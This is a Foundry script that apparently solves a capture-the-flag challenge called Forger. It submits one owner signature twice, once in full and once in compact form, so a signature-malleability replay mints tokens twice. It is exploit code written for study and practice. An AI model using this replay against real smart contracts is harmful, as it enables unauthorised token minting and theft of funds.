// SPDX-License-Identifier: MIT

pragma solidity ^0.8.30;

import { Script } from "forge-std/Script.sol";
import { Forger } from "../src/Forger.sol";
import { SignatureMalleability } from "../exploit/SignatureMalleability.sol";

contract ForgerSolverScript is Script {
    using SignatureMalleability for bytes;

    Forger public forger;

    bytes signature = hex"f73465952465d0595f1042ccf549a9726db4479af99c27fcf826cd59c3ea7809402f4f4be134566025f4db9d4889f73ecb535672730bb98833dafb48cc0825fb1c";
    uint256 amount = 100 ether;
    address receiver = 0x1D96F2f6BeF1202E4Ce1Ff6Dad0c2CB002861d3e;
    bytes32 salt = 0x044852b2a670ade5407e78fb2863c51de9fcb96542a07186fe3aeda6bb8a116d;
    uint256 deadline = 115792089237316195423570985008687907853269984665640564039457584007913129639935;

    function run() public {

        address instance = vm.envAddress("INSTANCE_ADDRESS");

        vm.startBroadcast();

        forger = Forger(instance);

        forger.createNewTokensFromOwnerSignature(
            signature,
            receiver,
            amount,
            salt,
            deadline
        );

        forger.createNewTokensFromOwnerSignature(
            signature.toCompact(),
            receiver,
            amount,
            salt,
            deadline
        );

        vm.stopBroadcast();

    }
}